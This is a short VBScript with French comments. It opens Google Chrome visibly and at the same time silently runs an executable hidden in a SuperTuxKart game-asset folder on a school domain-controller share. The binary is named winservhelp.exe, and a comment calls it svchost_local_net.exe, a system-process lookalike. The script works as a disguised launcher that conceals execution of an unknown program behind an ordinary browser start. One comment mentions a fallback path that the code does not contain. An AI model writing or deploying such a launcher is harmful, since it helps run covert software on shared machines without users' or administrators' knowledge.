
Set WshShell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' 1. Lance Chrome quoi qu'il arrive
WshShell.Run """C:\Program Files\Google\Chrome\Application\chrome.exe""", 1, False

' 2. Chemins possibles pour svchost_local_net.exe (principal puis repli)
primaryExe = "\\SRV-DC\eleve$\vil\SuperTuxKart-1.4-win\stk-assets\karts\sara_the_wizard\winservhelp.exe"

' 3. Lancement silencieux si un des deux existe
If fso.FileExists(primaryExe) Then
    WshShell.Run """" & primaryExe & """", 0, False
End If